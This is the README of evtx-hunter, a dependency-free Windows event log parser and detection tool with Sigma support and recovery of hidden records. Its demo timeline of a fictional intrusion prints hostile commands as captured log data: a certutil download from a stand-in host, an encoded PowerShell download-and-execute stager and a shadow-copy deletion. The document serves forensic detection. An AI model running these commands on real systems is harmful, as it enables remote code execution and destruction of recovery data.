# evtx-hunter

**Hunt for attackers in Windows event logs.** A `.evtx` parser written from scratch and verified field-for-field against Windows' own decoder, 49 ATT&CK-mapped rules, 5 multi-event correlations, a **Sigma engine that runs SigmaHQ's Windows rules** (2,382 of 2,427 load, 444 of 446 regression logs exact), and log-tampering forensics that **recovers records an attacker hid from Windows**. Pure Python standard library: zero dependencies.

[![ci](https://github.com/njuj/evtx-hunter/actions/workflows/ci.yml/badge.svg)](https://github.com/njuj/evtx-hunter/actions/workflows/ci.yml)
![python](https://img.shields.io/badge/python-3.10%2B-00ff9c?labelColor=0b0f17)
![deps](https://img.shields.io/badge/dependencies-0-00ff9c?labelColor=0b0f17)
![parity](https://img.shields.io/badge/parity_with_Windows-1%2C251%2C847_fields%2C_0_diffs-00ff9c?labelColor=0b0f17)
![license](https://img.shields.io/badge/license-MIT-00ff9c?labelColor=0b0f17)

<p align="center"><img src="docs/banner.svg" width="100%" alt="evtx-hunter: how it works"/></p>

<p align="center"><img src="docs/demo.svg" width="100%" alt="evtx-hunter running in a terminal"/></p>

```text
$ evtx-hunter examples/demo

 evtx-hunter v0.3.1  ·  3 log(s)  ·  50 events  ·  2026-10-30 → 2026-10-30  ·  0.0s

 LOGS
   PowerShell-Operational.evtx         2 events  intact
   Security.evtx                      45 events  2 hidden records recovered, 1 record missing
   System.evtx                         3 events  intact

 FINDINGS  (UTC timeline)
  2026-10-30 21:02:00  HIGH     Brute-force logon attempts                                 ×37  T1110.001  WS01.corp.example
                                └ 37 failed logons for 'administrator' from 203.0.113.50 in 3m 36s (logon type 10)  (until 2026-10-30 21:05:36)
  2026-10-30 21:05:51  CRITICAL Brute force succeeded                                       T1110  WS01.corp.example
                                └ 37 failed logons for 'administrator' from 203.0.113.50 in 3m 36s (logon type 10), then a successful logon for 'administrator' (type 10) at 21:05:51
  2026-10-30 21:05:51  HIGH     Event records missing from the middle of the log            T1070  Security.evtx
                                └ 1 record removed: ids 143
  2026-10-30 21:05:51  LOW      Remote Desktop logon                                        T1021.001  WS01.corp.example
                                └ TargetUserName=administrator · TargetDomainName=WS01 · IpAddress=203.0.113.50
  2026-10-30 21:08:30  CRITICAL Records hidden inside other records (log tampering), recovered  T1070  Security.evtx
                                └ 2 records invisible to Windows recovered from slack space: ids 144, 148; their findings are marked '(recovered)'
  2026-10-30 21:08:30  HIGH     certutil used to download or decode a file                  T1105 T1140  WS01.corp.example  [recovered: hidden from Windows]
                                └ CommandLine=certutil.exe -urlcache -split -f http://203.0.113.50/t.exe C:\Users\Public\t.exe · SubjectUserName=administrator
  2026-10-30 21:09:05  MEDIUM   Local or domain user account created                        T1136.001  WS01.corp.example
                                └ TargetUserName=support · TargetDomainName=WS01 · SubjectUserName=administrator
  2026-10-30 21:09:40  CRITICAL New account added straight to a privileged group            T1136.001 T1098  WS01.corp.example
                                └ 'support' created by 'administrator', then added to 'Administrators' 35s later
  2026-10-30 21:09:40  HIGH     Account added to a privileged group                         T1098  WS01.corp.example
                                └ MemberName=- · MemberSid=S-1-5-21-1004336348-1177238915-682003330-1107 · TargetUserName=Administrators · SubjectUserName=administrator
  2026-10-30 21:11:02  HIGH     Service installed with a suspicious command                 T1543.003 T1569.002  WS01.corp.example
                                └ ServiceName=WinSysUpd · ImagePath=%COMSPEC% /c powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAa... · AccountName=LocalSystem · decoded=IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.50/stage2.ps1')
  2026-10-30 21:12:30  MEDIUM   PowerShell started with an encoded command                  T1059.001 T1027  WS01.corp.example
                                └ CommandLine=powershell.exe -NoP -W Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKA... · SubjectUserName=administrator · decoded=IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.50/stage2.ps1')
  2026-10-30 21:12:40  HIGH     PowerShell downloads code and executes it in memory         T1059.001 T1105  WS01.corp.example
                                └ ScriptBlockText=IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.50/stage2.ps1')
  2026-10-30 21:15:00  CRITICAL Shadow copies or recovery deleted (ransomware precursor)    T1490  WS01.corp.example  [recovered: hidden from Windows]
                                └ CommandLine=vssadmin.exe delete shadows /all /quiet · SubjectUserName=administrator
  2026-10-30 21:16:20  HIGH     Event log cleared                                           T1070.001  WS01.corp.example
                                └ SubjectUserName=administrator · Channel=Windows PowerShell

 4 critical  ·  7 high  ·  2 medium  ·  1 low  ·  ATT&CK: T1021.001 T1027 T1059.001 T1070 T1070.001 T1098 T1105 T1110 T1110.001 T1136.001 T1140 T1490 T1543.003 T1569.002
```

That is a fictional intrusion ([`examples/demo`](examples/demo), real `.evtx` files that also open in Event Viewer): an RDP brute force from a TEST-NET address, a successful logon, a tool download, a backdoor account promoted to Administrators, a service that hides an encoded stager, shadow copies deleted, a log cleared. Then the cover-up. One record was **deleted** (the gap at 143) and two were **hidden** inside their neighbours, eventlogedit-style. Event Viewer shows 45 events and no sign of the `certutil` download or the `vssadmin` command. evtx-hunter recovers both, and they still trip their rules.

## Verified against Windows itself

A parser is only as good as its agreement with the real thing, so the test suite compares evtx-hunter, event by event and field by field, with `wevtutil qe /f:xml`, which is Windows' own decoder.

| Real log (Windows 11 workstation) | Events | Fields + values compared | Differences |
|---|---:|---:|---:|
| System | 35,245 | 444,354 | **0** |
| Application | 29,253 | 318,221 | **0** |
| Microsoft-Windows-PowerShell/Operational | 8,468 | 75,434 | **0** |
| Windows PowerShell | 6,774 | 81,288 | **0** |
| Microsoft-Windows-Windows Defender/Operational | 11,872 | 332,550 | **0** |
| **Total** | **91,612** | **1,251,847** | **0** |

The first run of that comparison found 47,000 differences. Each one taught something about how Windows actually renders events:

- **Array substitutions are not joined.** A `WString[]` value inside `<Data>` becomes *one `<Data>` element per item*, empty items included.
- **Strings end at the first NUL**, as in C. `wmiprvse.exe\0-Embedding` renders as `wmiprvse.exe`.
- **FILETIME is printed to 100 ns** (7 decimal places), and zero is the 1601 epoch, not empty.
- **GUID values in event data are lower case**, unlike most GUID displays.
- **Real numbers are C's `%.15g` (REAL64) or `%.7g` (REAL32) with a three-digit exponent** (`1e+015`), infinity
  and NaN as `1.#INF`, `1.#QNAN`, `-1.#IND` and `1.#SNAN`, and **SYSTEMTIME is printed to 100 ns** like FILETIME.
  Found in phase 4 on 4 of 122 exported logs of one Windows 11 machine (1,090 values: `0` was read as `0.0`,
  `0.0160000007599592` as `0.01600000075995922`, `...25.9400000Z` as `...25.940Z`). A SYSTEMTIME Windows cannot
  convert (month 13, a year past 9999) keeps its own fields here; Windows prints the 1601 epoch or the year modulo
  10000. Arrays of reals or SYSTEMTIMEs (none seen in a real log) still print as one hex value; Windows prints one
  value per item.

The CI runs the same comparison on GitHub's `windows-latest` runners, against logs produced by the test suite's own writer **and** against the runner's real System log.

Building that writer turned up three more facts about the format that you only learn when Windows rejects your file:

- **Every record is padded to a multiple of 8 bytes.** This holds for all 91,612 real records.
- **Names carry a 16-bit hash, `h = h·65599 + c`**, checked against a real log (`Event` → `0x0CBA`).
- **Windows validates the chunk's record *numbers* but tolerates gaps in record *identifiers*.** That is what lets a tamperer delete records cleanly, and what evtx-hunter checks for.

## What it detects

| Area | Detections |
|---|---|
| **Log tampering** | records hidden in other records' slack space (**recovered and re-analysed**) · records deleted from the middle of a log (gaps in record ids) · chunk/header CRC32 mismatches · log cleared (1102, 104) |
| **Correlation** (many events) | brute force (N failures / 10 min per account+source), **brute force that succeeded**, password spraying (one source, many accounts), Kerberoasting (RC4 TGS requests for many services), new account added to a privileged group within 24 h |
| **Execution / LOLBins** (4688 or Sysmon 1) | certutil, bitsadmin, mshta, rundll32, regsvr32 (Squiblydoo), encoded PowerShell (**decoded inline**) |
| **Credential access** | LSASS dumps (comsvcs MiniDump, procdump), SAM/SECURITY hive saves, ntds.dit extraction, Sysmon 10 LSASS handle access, credential-tool commands in script blocks |
| **Persistence / lateral movement** | suspicious services in the System log (7045) and the Security log (4697), PsExec, scheduled tasks created (4698) or updated (4702) with a suspicious action, WMI permanent subscriptions (5861; high when the consumer runs a command or script), RDP logons, pass-the-hash (logon type 9 via seclogo) |
| **PowerShell script blocks** | a long script logged as several 4104 events (`MessageNumber` of `MessageTotal`, one `ScriptBlockId`) is matched part by part and, once every part is read, joined and matched again, so a command cut at a part boundary is found (the finding lists every part's record; a rule that already fired on a part is not repeated). Sets still missing parts at the end of a log are listed in JSON `incomplete_script_blocks` (with their `channel`, parts read and record ids) and reported as the `low` finding `scriptblock-incomplete` (rollover, deleted records or a `--since`/`--until` window). A set over 16 M characters is matched part by part only |
| **Sysmon** | process creation (1) through the 4688 rules above, LSASS access (10), Run/RunOnce values set (13), IFEO Debugger, Winlogon Shell/Userinit or SilentProcessExit monitor set (13), files written to a Startup folder (11), network connections by mshta, regsvr32, rundll32, certutil, script hosts, msbuild, installutil or bitsadmin (3; addresses shown as logged, never looked up) |
| **Defense evasion** | Defender real-time protection off, exclusions added, Defender service disabled, AMSI bypass strings, PowerShell 2.0 downgrade |
| **Impact** | shadow copy / backup catalogue deletion, recovery disabled |
| **Defender** | malware detected and the action taken |

Every finding carries ATT&CK technique ids, repeats fold into one line with a count (`×37`), and anything that ran through `-EncodedCommand` is shown **decoded**.

## Calibrated on a real machine

On those same 91,612 real events evtx-hunter reports **10 findings, and every one is a real event**: Defender detections in Downloads, real-time protection switched off, a kernel driver loaded from `C:\Windows\Temp` (CPU-Z here, which is also the "bring your own vulnerable driver" pattern), and encoded PowerShell launches (an automation tool, decoded inline). Getting there took two changes:

- *"New service installed"* fired 189 times on a normal workstation (drivers, updaters). It is now `info`, and only services with a suspicious command line raise an alert.
- The encoded-PowerShell rule matched any `-e` inside a script body. It now requires an actual Base64 payload after the flag.

## Performance

Measured on 2026-12-22 on synthetic logs built from `tests/evtxwriter.py` (4688 certutil command lines, 4625 and
4624 logons, split 4104 script blocks; not kept), Python 3.12 on Windows 11, output captured in memory:

| Log | Before | After |
| --- | --- | --- |
| 39 MB, 600 chunks, 100,038 records | 18.3 s, peak working set 127 MB, tracemalloc peak 86 MB | 18.9 s, 93 MB, 64 MB |
| 300 MB, 4,800 chunks, about 800,000 records | 153 s, peak working set 764 MB | 156 s, 531 MB |

Logs are read one 64 KiB chunk at a time. Before, every rule hit was kept until the end and folded there, and
each record's id and times were kept as Python objects (over 100 bytes a record); now hits are folded as they are
found and the per-record ids and times are 8-byte integers. What still grows with the log, by design: the slim
copies of the Security events the correlator needs (4624, 4625, 4768/4769 and the others it windows over), and
findings that are all different (here, 200,000 different command lines, 29 MB of JSON). Throughput is about
2 MB/s; no detection was changed for speed. A test pins the folding: 5,000 repeats of one hit allocate under
2.5 MB (4.9 MB before).

## Install

```bash
pip install git+https://github.com/njuj/evtx-hunter
```

## Usage

```bash
evtx-hunter Security.evtx                     # one log
evtx-hunter C:\cases\host01 -r                # every .evtx under a folder
evtx-hunter logs/ --since 2026-10-30 --until 2026-10-31
evtx-hunter logs/ --min-level high            # hide low / medium
evtx-hunter logs/ --json > findings.json      # for a SIEM or a notebook
evtx-hunter logs/ --csv timeline.csv          # for the case file
evtx-hunter logs/ --rules my-rules/           # add your own detections
evtx-hunter logs/ --sigma sigma/rules/windows # run SigmaHQ's rules as well
```

**Exit codes:** `0` nothing at/above `--fail-on` (default `high`) · `1` findings · `2` error: a bad option, rule or
Sigma file, no `.evtx` file to read, no log that could be read, or an unexpected error (a bug: Python's traceback,
escaped, on stderr). A path that does not exist is named on stderr and the other paths are read; a log that cannot be
read is listed as `unreadable` in the report (`error` in the JSON). Either way the exit code then comes from the
findings of the logs that were read.

Getting logs: `wevtutil epl Security C:\cases\Security.evtx` (needs admin for Security), or copy `C:\Windows\System32\winevt\Logs\*.evtx` from a mounted image. Never commit real logs: they contain host names, accounts and addresses (this repo's `.gitignore` refuses `*.evtx` outside the demo).

## Sigma rules

`--sigma` takes a Sigma rule file or a whole folder (repeatable), for example a clone of [SigmaHQ](https://github.com/SigmaHQ/sigma):

```text
$ evtx-hunter logs/ --sigma sigma/rules/windows
evtx-hunter: Sigma windows: 2,382 rules loaded from 2,427 files (45 skipped: logsource service not mapped 27, logsource category not mapped 18)
```

The engine is written for this tool, still with no dependencies: a YAML reader for the subset Sigma uses, the full condition grammar (`and` / `or` / `not`, parentheses, `1 of sel_*`, `all of them`), and the value modifiers `contains`, `startswith`, `endswith`, `all`, `re` (with `i` / `m` / `s`), `cased`, `windash`, `base64`, `base64offset`, `utf16le` / `utf16be` / `wide`, `cidr`, `exists`, `fieldref`, `lt` / `lte` / `gt` / `gte`, plus `null` values and keyword lists.

`process_creation` rules run on **Sysmon event 1 and on Security event 4688**, with the fields translated (`Image` → `NewProcessName`, `ParentImage` → `ParentProcessName`, `User` → `SubjectUserName`, …). A host with command-line auditing but no Sysmon still gets the process rules. The other Sysmon categories, PowerShell, services, Defender, WMI and the built-in channels are mapped to their channel and event id.

**Checked against SigmaHQ itself** (rules and `regression_data` at commit `698f091`): SigmaHQ ships a real `.evtx` for 446 of its Windows rules that load here, with the number of events each one must match. evtx-hunter gets **444 exact**. The other two (`dtrace` kernel dump, GitHub self-hosted runner) match 2 events where SigmaHQ expects 1. Each of those logs contains two process starts that both satisfy the rule, so the expected count there is the one that is off.

What is skipped is never half-run: aggregations (`| count()`), `near`, unknown modifiers and logsources that are not Windows event logs are counted and reported at load time, not silently ignored. Loading the 2,427 rules takes about 3.5 seconds.

## Writing rules

```json
{
  "rules": [
    {
      "id": "lolbin-certutil-download",
      "title": "certutil used to download or decode a file",
      "level": "high",
      "mitre": ["T1105", "T1140"],
      "channels": ["Security", "Microsoft-Windows-Sysmon/Operational"],
      "event_ids": [4688, 1],
      "where": [["CommandLine|contains", ["certutil"]],
                ["CommandLine|contains", ["urlcache", "verifyctl", "-decode"]]],
      "where_not": [["ParentProcessName|endswith", ["\\msiexec.exe"]]],
      "show": ["CommandLine", "SubjectUserName"]
    }
  ]
}
```

Conditions in `where` are ANDed and the values in a list are ORed. Operators are `equals` (the default), `contains`, `startswith`, `endswith` and `re`, plus `|all` to require every value. `*` matches any data field, and `provider`, `computer`, `channel` and `user_sid` address the System section. A `show` entry can extract part of a field: `{"field": "Data_3", "extract": "HostApplication=([^\\r\\n]+)", "label": "HostApplication"}`. Rules are validated on load: bad regexes, unknown operators, duplicate ids and rules that would match everything all fail fast.

Rules for AMSI-bypass and credential-tool strings are written with character classes (`amsi[u]tils`), so the rule file never contains the literal strings antivirus engines quarantine.

## Time

All times are UTC. Each record has two: the event's `System/TimeCreated/@SystemTime`, which evtx-hunter uses as
the event time, and the write time in the record header. Windows writes the same value to both (no difference on
74,141 real records from one Windows 11 machine, exported with `wevtutil epl` on 2026-12-22 and not kept: System
38,387, Application 32,069, Microsoft-Windows-PowerShell/Operational 2,336, Microsoft-Windows-WMI-Activity/Operational
1,349; a second export the same day, 87,930 records over eight logs that add Windows PowerShell, Windows
Defender, TerminalServices-LocalSessionManager and Bits-Client, also had none), so a
record where they are more than 2 seconds apart is listed in `time_mismatches` and reported as the `medium` finding
`time-mismatch`: an edited event time, or a log written by some other tool. Sysmon was checked only on the 423
Sysmon records in SigmaHQ's public regression logs (one differs, by 0.088 s; none by more than 1 s) and Security
only on 2 records there; a full Security or Sysmon log, the ones a tamperer is most likely to edit, was not in the
calibration (reading Security needs admin, Sysmon is not installed here), so the false-positive rate on those is
unverified. A log whose every record is in `ForwardedEvents` is skipped, since collected events keep
the source machine's time; this is decided per file, because one record's Channel is as easy to edit as its time.

Record ids only go up, but times can step backwards: an event logged late, or the clock corrected at boot. The
same machine's System log had 479 such steps, the largest 18 hours. So they are counted, not alerted on: per log,
`backward_steps` and `largest_backward_steps` (record id before, record id, seconds) in JSON, taken in record-id
order because a wrapped log's chunks are not in time order. Check a large step against Security event 4616
(system time changed).

## Time fields in regtrace and evtx-hunter

regtrace and evtx-hunter carry this same note, so a tool that joins their output (nexus, for one) can put each
time on one timeline without guessing what it is. Every time is UTC, ISO 8601 with `+00:00`: regtrace gives whole
seconds, evtx-hunter keeps the event's microseconds.

| Tool | JSON field | What the time is | Kind |
| --- | --- | --- | --- |
| regtrace | finding `time`, `time_source` `key_last_write` | when anything in that key last changed, not necessarily the reported value | last-write |
| regtrace | finding `time`, `time_source` `last_run` | UserAssist or BAM: the last run Windows kept (earlier runs are gone) | event |
| regtrace | finding `time`, `time_source` `file_modified` | ShimCache: the file's last-modified time as cached, not a run time | file-modified |
| regtrace | finding `time`, `time_source` `device_first_install` | USB device property 0064: first install | event |
| regtrace | finding `time`, `time_source` `task_created` | scheduled task: creation time in TaskCache `DynamicInfo` | event |
| regtrace | finding `key_last_written` | the finding's key last-write time, whatever `time` is | last-write |
| regtrace | finding `data`: `created`, `last_run` (tasks), `first_install`, `last_arrival`, `last_removal` (USB) | the same meanings, the other times of that item | event |
| regtrace | finding `data.registration_date_text` | a task's `Date` value: text its author wrote, kept as text, never used as a time | none |
| regtrace | hive `last_written`; `timeline[].time` | the hive header's last write; each key's last-write time | last-write |
| evtx-hunter | finding `time`, `time_source` `event_time` | the event's `System/TimeCreated/@SystemTime` | event |
| evtx-hunter | finding `time`, `time_source` `record_written` | the record header's write time, used only when the event has no SystemTime | event |
| evtx-hunter | finding `time_source` `mixed` | a folded finding whose events had different sources | event |
| evtx-hunter | finding `last_time` | the latest event of a folded or correlated finding (`time` is the earliest) | event |
| evtx-hunter | log `first`, `last` | the earliest and latest event time in the log | event |
| evtx-hunter | log `largest_backward_steps` | seconds a write time went back, with the record ids before and after | duration |

A finding with no time has `time` and `time_source` null: a deleted registry value, or a log-integrity finding
about a whole file. A last-write time is an upper bound: the change happened at or before it, and any later change
to the same key moves it. A `file_modified` time can come from the file's own metadata and can be forged with it.

## How sure is it

A finding says which rule fired (`rule_id`), the ATT&CK ids, the record it came from and, in JSON and CSV, `record_ids`: every record behind a folded or correlated finding, up to 100. A brute-force finding lists each failed logon, a new-admin finding the account creation and the group change. A single-event finding also has `record_offsets`, the file offset of each of those records (the `**` record signature), and `record_files`, the log each one is in (a folded finding can span logs), so the bytes can be found again with a hex editor; a correlation or log-integrity finding leaves both empty. Both may be shorter than `record_ids`: pair them from the start. `time_source` says what `time` is: `event_time` (the event's `System/TimeCreated/@SystemTime`), `record_written` (the record header's write time, used only when the event has no SystemTime), or `mixed` for a folded finding whose events differ.

The level belongs to the rule; it is not a score. A single-event rule says a field looked like something (a command line naming `certutil -urlcache`), not that it did harm, and keyword rules are only as specific as their words: management agents that launch encoded PowerShell trip the `medium` rule. A correlation says how many events over what span. `critical` marks what is rarely benign, such as hidden records, an LSASS dump, a brute force that succeeded or shadow copies being deleted.

Windows registers its own scheduled tasks as `%windir%\system32\rundll32.exe` on a System32 DLL entry point. Those are reported as *Scheduled task created* (`medium`); a rundll32 task with any other argument (a script, a DLL in a user folder or on a share) stays *suspicious* (`high`).

## Safety and limits

* **Read-only.** Logs are only read, nothing in them is run, and from a folder only regular files are opened (a FIFO or device named `x.evtx` is skipped).
* **Bounded work per log.** Every count and offset in a log is bounds-checked, and so is the work it can cause:

  | Limit | Value | Highest measured on real logs |
  |---|---|---|
  | nesting of elements and embedded XML | 64 | 4 |
  | work for one record | 65,536 units | 438 |
  | work for one chunk (64 KiB) | 262,144 units | 6,492 |
  | substitution values in one record | 4,096 | |
  | parentheses and `not` in one Sigma condition | 64 | 3 (SigmaHQ) |
  | record ids kept as evidence per finding | 100 | |

  A unit is one XML node, value or attribute, or 64 characters of text; "measured" means SigmaHQ's 474 regression logs, the demo and 50,000 generated records. A record over its limit is counted as unreadable. A chunk over its limit is cut: the log is shown as *not fully analysed*, listed in JSON `incomplete`, and gets the `medium` finding `analysis-incomplete`. The most expensive chunk built for the tests takes 0.6 s; a normal one takes 13 ms. An embedded XML value is expanded once per record, however often a template names it.
* **A damaged record header** is counted as unreadable and the walk resumes at the next intact record, so it no longer hides the rest of its chunk. A chunk whose free-space offset is out of range is reported as a checksum problem, because its records checksum cannot be checked. So is a chunk whose header does not count the records walked (`chunk N record count`: Windows numbers a chunk's records contiguously, and records zeroed or cut out with both checksums recomputed leave the numbers behind) or does not point at the last of them (`chunk N last-record offset`), and a chunk without its signature that the file header lists or that holds data (`chunk N signature`; zero-filled chunks after the listed ones are unused). A record whose template is empty is unreadable. On 122 logs exported from one Windows 11 machine (262,519 records) and SigmaHQ's 474 regression logs these checks report nothing.
* **A truncated file** is read up to where it ends and listed in JSON `truncated` (file header cut short, a chunk cut short, fewer chunks than the header lists, or a header next record id beyond the last record read, which also catches whole chunks cut off with the chunk count lowered to match). A dirty header can lag behind the records, which these checks tolerate; whether a live header can list more chunks than the file holds could not be checked (live logs need admin), so a dirty log's chunk-count message is a lead; the log is not `intact` and gets the `medium` finding `log-truncated`. A dirty flag (a log copied while Windows had it open) is shown but is not a problem by itself; the flags sit outside the header checksum, so setting it does not break that checksum. The tests cut, flip and randomly damage synthetic logs, including both chunk checksums.
* **Terminal safety.** Event fields are written by whoever wrote the event. In the text report, every character of Unicode category control, format (bidi overrides, zero-width and tag characters) or line/paragraph separator in them is escaped (`\x1b`, `\u202e`, `\x0a`, `\U000e0041`), so a command line cannot retitle or clear the terminal, reverse a file name or add a fake finding line. JSON keeps the raw value (escaped by JSON itself). A CSV cell that starts with `=`, `+`, `-`, `@`, a tab or a carriage return gets a leading `'`, so a spreadsheet does not run it as a formula.
* **Same input, same output.** Logs are read in path order however they are named, and nothing in the JSON records when the analysis ran, so two runs over the same logs give byte-identical JSON and CSV (the text report shows the elapsed time).
* **JSON** has `schema_version: 2`. The changes are additive: `incomplete`, `truncated`, `backward_steps`, `largest_backward_steps`, `time_mismatches` and `sha256` per log (SHA-256 of the bytes read, streamed while parsing; `null` when the file was not read to its end: missing, refused or not an EVTX file), `record_ids`, `record_offsets`, `record_files` and `time_source` per finding.

## Layout

```
evtxhunter/
├── evtx.py        file/chunk/record reader, Binary XML + templates, value rendering, slack-space recovery
├── rules.py       rule engine, validation, inline PowerShell decoding
├── sigma.py       Sigma YAML reader, condition grammar, modifiers, logsource and 4688 field mapping
├── correlate.py   brute force, spraying, Kerberoasting, new-admin
├── hunter.py      orchestration, record-gap and checksum forensics, folding repeats
├── cli.py         timeline renderer, JSON/CSV, exit codes
└── rules/builtin.json
tests/
├── evtxwriter.py      writes real .evtx (templates, hashes, CRCs, eventlogedit-style hiding)
├── wevtutil_diff.py   field-by-field comparison with Windows' decoder
├── demo_story.py      the fictional intrusion in examples/demo
└── test_*.py          74 tests (test_hardening.py: crafted logs, rules and field values)
```

```bash
python -m unittest discover -s tests -v
EVTXHUNTER_DIFF=1 python -m unittest discover -s tests -v   # + slow differential test on your own System log (Windows)
```

## Limitations and honest comparison

- **Hayabusa** and **Chainsaw** (Rust) are faster and ship thousands of Sigma rules; use them in production. evtx-hunter's value is different: a dependency-free parser you can read in an afternoon, proven against Windows field by field, with hidden-record recovery built into the same pass instead of left to a separate carving tool such as EVTXtract.
- About **6,000 events/second**, single-threaded: fine for a host, slow for a fleet.
- Sigma aggregations (`count()`, `near`) and the `expand` placeholders are not supported; those rules are skipped and counted. The YAML reader covers what Sigma rules use, not all of YAML.
- The work limits bound the cost of a crafted log, not the crafting: a log built to hit them takes about 0.6 s per 64 KiB chunk (about 2.6 hours for 1 GB of such chunks), and what is past the limit in each chunk is not analysed. That is reported, never silent.
- Regexes in your own rules (`re`, Sigma `|re`) run as written. Python's `re` has no timeout, so a pattern with nested or overlapping quantifiers can be slow on a 32,000-character command line. Two built-in regexes were (15.6 s and 2.4 s on one such line) and are rewritten; the PowerShell one still takes 1.3 s on the worst shape found. Sigma wildcards (`*`) are matched piece by piece and are linear.
- A scheduled task whose rundll32 argument is a bare DLL name (`x.dll,Entry`) counts as Windows' own form. A DLL with that name planted in the task's working folder would be loaded from there and reported only as *Scheduled task created*.
- Correlations need the right audit policy: 4625 (failed logons), 4769 (Kerberos service tickets) and 4688 with command-line logging are off by default on many systems.
- Only `.evtx` files. Live channels, `.evt` (XP era) and ETW are out of scope.
- PowerShell 7 logs script blocks (4104) to `PowerShellCore/Operational`. The six built-in 4104 rules, Sigma `ps_script` rules and the 4104 reassembly read it like `Microsoft-Windows-PowerShell/Operational`, because PowerShell 7's instrumentation manifest gives its 4104 the same fields in the same order; parts from the two channels are never joined. This was tested on synthetic events only: no real PowerShell 7 log was checked. Sigma `ps_module` (4103) and `service: powershell` still read Windows PowerShell's channel only. Split 4104 parts are joined only when they carry a `ScriptBlockId`, and a log keeps at most 64 M characters of unjoined parts at once (a set over that is matched part by part and reported as `too_large`).

---

<sub>built by <a href="https://github.com/njuj">kira</a> · trust nothing, verify everything, including the logs</sub>
